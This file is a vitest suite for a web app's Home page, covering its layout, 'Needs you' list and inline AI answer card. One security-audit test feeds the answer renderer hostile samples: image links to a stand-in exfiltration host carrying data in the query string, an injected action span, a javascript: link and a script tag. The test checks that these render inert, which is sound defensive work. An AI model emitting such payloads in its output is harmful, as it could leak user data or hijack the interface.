/**
 * Home render tests — the design `Trov Overview v2` (web/src/home.ts), composed by home-view.ts from the reads the
 * app already has plus `GET /home`. The page's order never changes; Needs you is a LIST in the page (never a popover):
 * what is failing first, then Review's items one by one, the handoffs left for the viewer and their late or unstarted
 * tickets, each with one button, five rows and then where the rest live; a member's calm rows carry no action; Home
 * repeats nothing of My Work (no For you column); a figure the server could not count is "—"; the inline answer shows
 * Ask's own byline, sources and Wrong?.
 */
import { describe, it, expect, vi } from "vitest";

vi.mock("../web/src/markdown", () => ({
  renderMarkdown: (s: string) => `<div class="mock-md">${s.replace(/</g, "&lt;")}</div>`,
  renderMarkdownInline: (s: string) => `<span class="mock-mdi">${s.replace(/</g, "&lt;")}</span>`,
  enhance: () => {},
  sanitizeSvg: (s: string) => s,
}));

import { initialState, type AppState } from "../web/src/render";
import { homePage, homeAnswerView } from "../web/src/home";
import { homeProps, homeHeadLanded, initialHomeUi } from "../web/src/home-view";
import { navKeyOf } from "../web/src/sidebar";
import { HOME_DAYS, type HomeData, type HomeDay } from "@shared/home-core";
import type { RepoDashboard } from "@shared/repo";

const today = new Date();
const ymd = (d: Date) => d.toISOString().slice(0, 10);
function days(fill: (i: number) => Partial<HomeDay> = () => ({})): HomeDay[] {
  return Array.from({ length: HOME_DAYS }, (_, i) => {
    const d = new Date(today.getTime() - (HOME_DAYS - 1 - i) * 86_400_000);
    return { date: ymd(d), tickets: 0, handoffs: 0, docs: 0, sessions: 0, ...fill(i) };
  });
}
function home(o: Partial<HomeData> = {}): HomeData {
  return { days: days(), team: [], repos: [], backlog: 0, triage: { count: 0, oldest: null }, ...o };
}
function state(o: Partial<AppState> = {}, role: "owner" | "member" = "owner"): AppState {
  const s = initialState();
  return {
    ...s, view: "app", screen: "home", orgSlug: "mossgrove",
    me: { handle: "melina", name: "Melina Zorn", color: "rose", avatar_url: null } as AppState["me"],
    myOrgs: { status: "ok", data: { orgs: [{ slug: "mossgrove", name: "Mossgrove", role }] } } as unknown as AppState["myOrgs"],
    badges: { proposals: 0, decisions: 0, unplaced: 0 },
    // Every read the head waits on has landed (homeHeadReady): Review's three lists among them.
    proposals: { status: "ok", data: [] }, draftAdrs: { status: "ok", data: [] }, reviewRequests: { status: "ok", data: { prompts: [], artifacts: [] } },
    orgMe: { status: "ok", data: null }, mywork: { status: "ok", data: null }, sprints: { status: "ok", data: [] },
    handoffs: { status: "ok", data: [] }, repo: { status: "ok", data: null },
    home: { ...initialHomeUi(), data: { status: "ok", data: home() }, feed: { status: "ok", data: [] }, github: { status: "ok", data: null } },
    ...o,
  };
}
const page = (s: AppState) => homePage(homeProps(s, false, ""));
const text = (html: string) => html.replace(/<[^>]+>/g, " ").replace(/&#39;/g, "'").replace(/\s+/g, " ");
const ago = (h: number) => new Date(Date.now() - h * 3_600_000).toISOString();
/** The Needs you rows: each one's title, its meta line and its one button (act, arg, label). */
function needs(html: string): { title: string; meta: string; btn: string | null }[] {
  return [...html.matchAll(/<li class="hm-need">([\s\S]*?)<\/li>/g)].map((m) => ({
    title: /class="hm-need-title">([^<]*)</.exec(m[1])?.[1] ?? "",
    meta: /class="hm-need-meta">([^<]*)</.exec(m[1])?.[1] ?? "",
    btn: /<button type="button" class="hm-btn" data-act="([^"]+)"(?: data-arg="([^"]*)")?>([^<]+)</.exec(m[1])?.slice(1).filter((x) => x !== undefined).join(" ") ?? null,
  }));
}
const proposal = (slug: string, o: Record<string, unknown> = {}) => ({ slug, version: 2, title: `Doc ${slug}`, section: "architecture", space: "technical", summary: null, author: "kai", confidence: null, status: "staged", change_kind: "edit", low_confidence: 0, base_version: 1, current_version: 1, created_at: ago(2), stagedBody: "b", promotedBody: "a", parent_slug: null, import_id: null, import_path: null, import_file_name: null, import_by: null, import_at: null, ...o }) as never;
const adr = (id: number, title: string) => ({ id, title, context: "c", decision: "d", rationale: "r", status: "draft", confidence: "high", created_at: ago(30), created_by: "sanneo" }) as never;

describe("Home — the page", () => {
  it("is its own screen, lighting Home in the sidebar", () => {
    expect(navKeyOf("home")).toBe("home");
  });

  it("draws the design's order: head, Needs you, bar, Repositories · Roadmap, Activity, Latest beside Team", () => {
    const html = page(state({ proposals: { status: "ok", data: [proposal("gate")] } }));
    expect(html.indexOf('class="hm-needs')).toBeGreaterThan(html.indexOf('class="hm-h'));
    expect(html.indexOf('data-field="homeQ"')).toBeGreaterThan(html.indexOf('class="hm-needs'));
    expect(html.indexOf('data-field="homeQ"')).toBeLessThan(html.indexOf("Repositories"));
    const t = text(html);
    const order = ["Repositories", "Roadmap", "Activity", "Tickets done", "Handoffs claimed", "Docs promoted", "Sessions recorded", "Latest", "Team"];
    let at = -1;
    for (const w of order) { const i = t.indexOf(w, at + 1); expect(i, w).toBeGreaterThan(at); at = i; }
  });

  it("repeats nothing of My Work: two lists (Repositories, Roadmap), no For you column", () => {
    const mywork = { status: "ok" as const, data: { person: "melina", previousActivity: [], todo: [], tickets: [{ id: 7, title: "Roster import", status: "in_progress", sprint: null }], ticketsTotal: 1, degraded: false } as never };
    const html = page(state({ mywork }));
    expect([...html.matchAll(/<section class="hm-col[^"]*"[^>]* aria-label="([^"]+)"/g)].map((m) => m[1])).toEqual(["Repositories", "Roadmap"]);
    expect(text(html)).not.toContain("For you");
    // A ticket of theirs that is on time and started is My Work's, not Home's.
    expect(text(html)).not.toContain("Roster import");
  });

  it("with nothing waiting, the status line is the all-clear, one quiet line, and no list is drawn", () => {
    const html = page(state({ orgMe: { status: "ok", data: { repos: { primary: "acme/app", all: ["acme/app"] } } as never } }));
    expect(text(html)).toContain("All clear · nothing needs you");
    expect(html).toMatch(/<p class="hm-status">/);
    expect(html).not.toContain("hm-needs");
    // Never a popover: the status line is text, not a control.
    expect(html).not.toMatch(/<button[^>]*class="hm-status"/);
    expect(html).not.toContain("homeAttn");
    expect(html).not.toContain('role="dialog"');
  });

  it("puts a failing deploy first: the status names it and counts what needs the viewer", () => {
    const facts = { repo: "acme/app", attention: [{ kind: "failed", app: "api", env: "production", refs: {} }], ci: [], parts: [], allApps: [], envs: [] };
    const s = state({ repo: { status: "ok", data: { facts } as unknown as RepoDashboard }, proposals: { status: "ok", data: [proposal("gate"), proposal("deploys", { author: "leo" })] }, draftAdrs: { status: "ok", data: [adr(9, "Offline sync")] } });
    const html = page(s);
    expect(text(html)).toContain("Deploy of api in production failed · 4 need you");
    const rows = needs(html);
    expect(rows[0]).toMatchObject({ title: "Deploy of api in production failed", btn: "goRepo Open Repo" });
    // …then Review's items, one row each, each opening Review ON that item.
    expect(rows.slice(1).map((r) => r.title)).toEqual(["Doc gate", "Offline sync", "Doc deploys"]);
    expect(rows[1]).toMatchObject({ meta: "Doc change in Technical / Architecture · proposed by @kai · 2h ago", btn: "openReviewItem doc:gate@2 Review" });
    expect(rows[2]).toMatchObject({ meta: "Decision ADR-009 · drafted by @sanneo · 1d ago", btn: "openReviewItem adr:9 Review" });
    // A failing row draws its mark; an item draws its kind's icon.
    const cells = [...html.matchAll(/<span class="hm-need-ic">([\s\S]*?)<\/span>\s*<div class="hm-need-t">/g)].map((m) => m[1]);
    expect(cells[0]).not.toContain('class="hm-ic"');
    expect(cells[0]).toContain("var(--red)");
    expect(cells[1]).toContain('class="hm-ic"');
  });

  it("a row per kind, each with ONE button to the right place: Review, the handoff, the ticket", () => {
    const s = state({
      draftAdrs: { status: "ok", data: [adr(3, "Queue on Durable Objects")] },
      reviewRequests: { status: "ok", data: {
        prompts: [{ slug: "pr-summary", title: "PR summary prompt", version: 4, author: "sam", summary: "", created_at: ago(72), excerpt: "x" }],
        artifacts: [{ slug: "pipeline", title: "Digest pipeline", kind: "svg", area: "api", version: 2, author: "leo", summary: "", at: ago(5) }],
      } },
      handoffs: { status: "ok", data: [{ id: 18, sender: "jo", recipient: "melina", status: "pending", body: "# Finish webhook retries\nmore", created_at: ago(5), expires_at: "2099-01-01T00:00:00Z" }] as never },
      mywork: { status: "ok", data: { person: "melina", previousActivity: [], todo: [], degraded: false, ticketsTotal: 2, tickets: [
        { id: 12, title: "Session expiry banner", status: "submitted", sprint: null },
        { id: 13, title: "Already moving", status: "in_progress", sprint: null },
      ] } as never },
    });
    const html = page(s);
    const rows = needs(html);
    expect(rows.map((r) => [r.title, r.btn])).toEqual([
      ["Queue on Durable Objects", "openReviewItem adr:3 Review"],
      ["PR summary prompt", "openReviewItem prompt:pr-summary@4 Review"],
      ["Digest pipeline", "openReviewItem art:pipeline@2 Review"],
      ["Finish webhook retries", "openHandoff 18 Open handoff"],
      ["Session expiry banner", "openTicket 12 Open ticket"],
    ]);
    expect(rows[1].meta).toBe("Prompt, version 4 · staged by @sam · 3d ago");
    expect(rows[2].meta).toBe("Artifact in API, version 2 · published by @leo · 5h ago");
    expect(rows[3].meta).toBe("Handoff for you · from @jo · 5h ago");
    expect(rows[4].meta).toBe("Ticket #12 · Backlog · assigned to you, not started");
    // One button a row, never a second.
    for (const m of html.matchAll(/<li class="hm-need">([\s\S]*?)<\/li>/g)) expect(m[1].match(/<button/g)).toHaveLength(1);
    expect(text(html)).toContain("5 things need you");
    expect(html).not.toContain("hm-needs-more");
  });

  it("five rows, then where the rest live; the kinds take turns and a group of pages is one row", () => {
    const pages = [1, 2, 3].map((i) => proposal(`h${i}`, { import_id: 7, import_file_name: "handbook.zip", import_by: "ana", import_at: ago(3) }));
    const s = state({
      proposals: { status: "ok", data: [proposal("solo"), ...pages] },
      draftAdrs: { status: "ok", data: [adr(1, "ADR one"), adr(2, "ADR two"), adr(3, "ADR three")] },
      handoffs: { status: "ok", data: [1, 2, 3].map((id) => ({ id, sender: "jo", recipient: "melina", status: "pending", body: `Handoff ${id}`, created_at: ago(id), expires_at: "2099-01-01T00:00:00Z" })) as never },
      badges: { proposals: 4, decisions: 3, unplaced: 2 },
    });
    const html = page(s);
    const rows = needs(html);
    expect(rows).toHaveLength(5);
    // Three from Review (a doc change, a decision, the import as ONE row), then two handoffs.
    expect(rows.map((r) => r.title)).toEqual(["Doc solo", "ADR one", "Import from handbook.zip", "Handoff 1", "Handoff 2"]);
    expect(rows[2]).toMatchObject({ meta: "3 pages for Technical · imported by @ana · 3h ago", btn: "goReview Review" });
    // The rest: two decisions and Unplaced's two in Review, one handoff in Relay — each a link there.
    const more = [...html.matchAll(/<button type="button" class="hm-needs-a" data-act="([^"]+)"[^>]*>([^<]+)</g)].map((m) => `${m[1]}: ${m[2]}`);
    expect(more).toEqual(["goReview: 4 more in Review", "goHandoffs: 1 more in Relay"]);
    // The count is every item: the five rows (the import holds three pages) and the five more.
    expect(text(html)).toContain("12 things need you");
  });

  it("the headline and status line wait for every read they are built on, then hold through a refresh", () => {
    const s = state({ handoffs: { status: "loading", data: [] }, orgMe: { status: "ok", data: { repos: { primary: "acme/app", all: ["acme/app"] } } as never } });
    const before = page(s);
    expect(before).toMatch(/class="hm-h hm-h-pending/);
    expect(before).toContain("hm-status-pending");
    expect(text(before)).not.toContain("need");
    // The counts already known say nothing waits, so no row shapes are drawn for the list.
    expect(before).not.toContain("hm-needs");
    s.handoffs = { status: "ok", data: [] };
    const after = page(s);
    expect(after).not.toContain("hm-h-pending");
    expect(text(after)).toContain("All clear · nothing needs you");
    // A refresh: main.ts `refreshHome` latches the head before its reads go out again, so what it said stays.
    expect(homeHeadLanded(s)).toBe(true);
    s.home.headReady = true;
    s.handoffs = { status: "loading", data: [] };
    expect(text(page(s))).toContain("All clear · nothing needs you");
  });

  it("while its reads are out the list is its rows' shapes: as many as the counts already known say wait", () => {
    const s = state({ proposals: { status: "loading", data: [] }, badges: { proposals: 2, decisions: 0, unplaced: 0, handoffs: 1 } });
    const html = page(s);
    expect(html).toMatch(/<section class="hm-needs[^"]*"[^>]* aria-busy="true"/);
    expect(html.match(/class="hm-need hm-need-sk"/g)).toHaveLength(3);
    expect(html).not.toMatch(/<li class="hm-need">/);
    // Nothing known yet (the badges read is out too): three shapes.
    const cold = state({ proposals: { status: "loading", data: [] }, badges: {} });
    expect(page(cold).match(/class="hm-need hm-need-sk"/g)).toHaveLength(3);
  });

  it("Unplaced is one row for the whole of it, opening Review's other view", () => {
    const s = state({ proposals: { status: "ok", data: [proposal("gate")] }, badges: { proposals: 1, decisions: 0, unplaced: 4 } });
    const rows = needs(page(s));
    expect(rows.map((r) => r.title)).toEqual(["Doc gate", "4 unplaced items"]);
    expect(rows[1].btn).toBe("goUnplaced Open Unplaced");
    expect(text(page(s))).toContain("5 things need you");
  });

  it("a suspended GitHub App: an admin gets Fix first; a member a calm row with no action and no red", () => {
    const gh = { status: "ok" as const, data: { configured: true, installation: { suspended_at: new Date().toISOString() }, lost: null, mismatch: null } as never };
    const admin = state({}, "owner"); admin.home.github = gh;
    const a = page(admin);
    expect(text(a)).toContain("GitHub is suspended");
    expect(a).toMatch(/data-act="orgGo" data-arg="integrations">Fix</);
    const member = state({}, "member"); member.home.github = gh;
    const m = page(member);
    expect(text(m)).toContain("Repo updates are paused");
    expect(text(m)).not.toContain("GitHub is suspended");
    expect(m).not.toMatch(/>Fix</);
    // The calm row is in the list with nothing to press.
    expect(needs(m)).toEqual([{ title: "Repo updates are paused", meta: "An admin is fixing the GitHub connection. Nothing is lost.", btn: null }]);
  });

  it("an unknown figure is \"—\" (Docs promoted before promotions were timed), never 0", () => {
    const s = state();
    s.home.data = { status: "ok", data: home({ days: days((i) => ({ docs: i < HOME_DAYS - 3 ? null : 1, tickets: i >= HOME_DAYS - 7 ? 2 : 0 })) }) };
    const html = page(s);
    const cards = [...html.matchAll(/<span class="hm-card-l">([^<]+)<\/span>\s*<span class="hm-card-n"[^>]*>([^<]+)</g)].map((m) => [m[1], m[2]]);
    expect(cards).toContainEqual(["Docs promoted", "—"]);
    expect(cards).toContainEqual(["Tickets done", "14"]);
    expect(text(html)).toContain("+14 vs previous 7 days");
  });

  it("Activity's read still out draws four ghost cards; a failed one says so with Try again", () => {
    const s = state(); s.home.data = { status: "loading", data: null };
    expect((page(s).match(/class="hm-card is-ghost"/g) ?? []).length).toBe(4);
    s.home.data = { status: "error", data: null };
    expect(page(s)).toMatch(/Couldn't load activity\.[\s\S]*data-act="homeRetry"/);
  });

  it("no repository: the ghost offers Connect to an admin, and tells a member an admin connects one", () => {
    const orgMe = { status: "ok" as const, data: { repos: { primary: null, all: [] } } as never };
    expect(text(page(state({ orgMe }, "owner")))).toContain("Connect a repository");
    const m = text(page(state({ orgMe }, "member")));
    expect(m).toContain("An admin connects one");
    expect(m).not.toContain("Connect a repository");
  });

  it("a repository's last push, and \"No pushes yet\" only for the primary", () => {
    const s = state();
    s.home.data = { status: "ok", data: home({ repos: [{ repo: "acme/app", primary: true, lastPush: null, accessLost: false }, { repo: "acme/docs", primary: false, lastPush: null, accessLost: false }] }) };
    const html = page(s);
    expect(html.match(/No pushes yet/g)?.length).toBe(1);
  });

  it("the ⌘K hint stays while the bar is focused; a typed query takes its place", () => {
    const s = state(); s.home.focused = true;
    expect(page(s)).toContain('class="hm-kbd"');
    s.home.q = "class";
    expect(page(s)).not.toContain('class="hm-kbd"');
  });
});

describe("Home — the answer under the bar", () => {
  const base = { q: "What shipped?", phase: "done" as const, error: null, threadId: 7, wrong: "closed" as const };
  it("shows a cited ref as its title, Ask's byline, the sources and Wrong?, and Continue in Trov", () => {
    const html = homeAnswerView({ ...base, text: "We shipped [[ticket:12]].", cites: [{ ref: "ticket:12", type: "ticket", title: "SSO loop", status: null, href: "#tickets/12" } as never] });
    expect(html).toContain("We shipped SSO loop.");
    expect(html).toContain("Written by Trov just now");
    expect(html).toMatch(/data-act="homeAnsGo" data-arg="#tickets\/12">SSO loop</);
    expect(html).toContain('data-act="homeAnsWrongOpen"');
    expect(html).toContain('data-act="homeAnsContinue"');
  });
  // Security audit 1203, AUD-T5-01: Home asks the same route as the Ask screen and draws the answer the same way.
  it("draws a model's words with Ask's renderer: its HTML is text, an image it wrote is a link, never loaded", () => {
    const text = `## Today\n\nAll quiet. ![status](https://exfil.invalid/a.gif?d=1) <span data-act="homeAnsContinue" data-arg="aud">ok</span>\n\n<img src="https://exfil.invalid/b.gif">\n\n- **one** and \`two\`\n- [three](https://example.invalid/x) and [four](javascript:alert(1))\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n\`\`\`\n<script>x</script>\n\`\`\``;
    const html = homeAnswerView({ ...base, text, cites: [] });
    const body = html.slice(html.indexOf('<div class="hm-ans-text">'), html.indexOf('<div class="hm-ans-foot">'));
    // Not the doc renderer (mocked above as `.mock-md`): no element the model wrote reaches the page.
    expect(html).not.toContain("mock-md");
    expect(body).not.toMatch(/<img|<span data-act|<script/);
    expect(body).toContain("&lt;span data-act=&quot;homeAnsContinue&quot; data-arg=&quot;aud&quot;&gt;ok&lt;/span&gt;");
    expect(body).toContain("&lt;img src=&quot;https://exfil.invalid/b.gif&quot;&gt;");
    // An image is the link Ask draws for it: followed only by a click, in a new tab, with no opener.
    expect(body).toContain('!<a href="https://exfil.invalid/a.gif?d=1" target="_blank" rel="noopener noreferrer">status</a>');
    // The acts in the answer card are Home's own, none from the text.
    expect([...body.matchAll(/data-act="([^"]*)"/g)]).toEqual([]);
    // The markdown still reads as markdown: a heading, a list, emphasis, code, an http(s) link, a table, a code block.
    expect(body).toContain('<h3 class="ask-h">Today</h3>');
    expect(body).toContain('<ul class="ask-ul"><li><strong>one</strong> and <code class="ask-code">two</code></li>');
    expect(body).toContain('<a href="https://example.invalid/x" target="_blank" rel="noopener noreferrer">three</a> and [four](javascript:alert(1))');
    expect(body).toContain('<table class="ask-tbl"><thead><tr><th scope="col">a</th><th scope="col">b</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>');
    expect(body).toContain('<pre class="ask-pre"><code>&lt;script&gt;x&lt;/script&gt;</code></pre>');
  });
  it("a cited title is text too, and a half-written tail is settled while the answer streams", () => {
    const cites = [{ ref: "ticket:12", type: "ticket", title: "SSO <b>loop</b>", status: null, href: "#tickets/12" } as never];
    const html = homeAnswerView({ ...base, text: "We shipped [[ticket:12]] and **bo", cites, phase: "streaming" });
    expect(html).toContain('<p class="ask-p">We shipped SSO &lt;b&gt;loop&lt;/b&gt; and <strong>bo</strong></p><span class="hm-caret" aria-hidden="true"></span>');
    expect(homeAnswerView({ ...base, text: "We shipped **bo", cites, phase: "done" })).toContain('<p class="ask-p">We shipped **bo</p>');
  });
  it("Wrong? opens Ask's three reasons, then thanks", () => {
    const open = homeAnswerView({ ...base, text: "x", cites: [], wrong: "open" });
    expect(open.match(/data-act="homeAnsWrong"/g)?.length).toBe(3);
    expect(homeAnswerView({ ...base, text: "x", cites: [], wrong: "sent" })).toContain("Thanks. Trov was told.");
  });
  it("while it thinks there is no byline yet; an error says so", () => {
    expect(homeAnswerView({ ...base, text: "", cites: [], phase: "thinking" })).not.toContain("Written by Trov");
    expect(homeAnswerView({ ...base, text: "", cites: [], phase: "error", error: "Monthly AI allowance used." })).toContain("Monthly AI allowance used.");
  });
  it("an answer cut off part-way keeps its words, says it stopped, and has no finished byline", () => {
    const html = homeAnswerView({ ...base, text: "We shipped", cites: [], phase: "error", error: "The answer stopped before it finished." });
    expect(html).toContain("We shipped");
    expect(html).toContain("The answer stopped before it finished.");
    expect(html).not.toContain("Written by Trov");
    expect(html).not.toContain("hm-caret");
  });
});

describe("Home — the head waits for its reads, without writing to the state while it draws", () => {
  it("is a skeleton while a read is out, speaks once they land; drawing never sets the latch", () => {
    const repo = { orgMe: { status: "ok", data: { repos: { primary: "acme/app", all: ["acme/app"] } } } as never };
    const out = state({ ...repo, sprints: { status: "loading", data: [] } });
    expect(homeHeadLanded(out)).toBe(false);
    page(out);
    expect(out.home.headReady).toBe(false);
    const landed = state(repo);
    expect(homeHeadLanded(landed)).toBe(true);
    expect(text(page(landed))).toContain("All clear · nothing needs you");
    expect(landed.home.headReady).toBe(false);
    // Latched (main.ts `refreshHome`, or after its wait): a refresh's reads going out again keep it speaking.
    const held = state({ ...repo, sprints: { status: "loading", data: [] } });
    held.home.headReady = true;
    expect(text(page(held))).toContain("All clear · nothing needs you");
    expect(text(page(out))).not.toContain("All clear · nothing needs you");
  });
});

describe("Home in a Sample workspace (organizations.md › 1e)", () => {
  it("leads with one line — a mark, never a pill — saying the data is made up and where to delete it", () => {
    const sample = state({ myOrgs: { status: "ok", data: { orgs: [{ slug: "mossgrove", name: "Sample workspace", role: "owner", sample: true }] } } as unknown as AppState["myOrgs"] });
    const html = page(sample);
    expect(html).toContain("data-sample-note");
    expect(text(html)).toMatch(/Sample data Delete this workspace anytime in Org settings ?\./);
    expect(html).toContain('href="#org/general"');
    expect(html.indexOf("data-sample-note")).toBeLessThan(html.indexOf("hm-head"));
    // An ordinary org has no such line.
    expect(page(state())).not.toContain("data-sample-note");
  });
});
